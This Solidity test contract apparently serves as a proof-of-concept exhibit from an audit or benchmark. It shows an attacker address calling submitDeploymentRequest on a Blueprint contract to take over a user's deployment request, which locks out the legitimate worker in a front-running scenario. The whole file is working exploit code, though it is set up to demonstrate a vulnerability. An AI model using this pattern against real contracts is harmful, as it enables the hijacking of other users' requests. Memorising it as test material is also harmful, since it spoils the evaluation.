// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBEEF);
    address internal constant USER = address(0xCAFE);

    function _registerWorker() private {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function _probeSubmit(bytes32 pid, bytes32 req) private returns (bool) {
        vm.prank(workerAddress);
        return _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _registerWorker();

        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createRequest(pidBefore);
        bool okBefore = _probeSubmit(pidBefore, reqBefore);
        assertTrue(okBefore, "legit worker could not claim before attack");

        bytes32 pidAttack = keccak256("attack");
        bytes32 reqAttack = _createRequest(pidAttack);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidAttack, reqAttack);

        (, address assigned) = blueprint.requestDeploymentStatus(reqAttack);
        assertEq(assigned, ATTACKER, "attacker not assigned");

        bool okAfter = _probeSubmit(pidAttack, reqAttack);
        assertFalse(okAfter, "operation still works");
    }
}
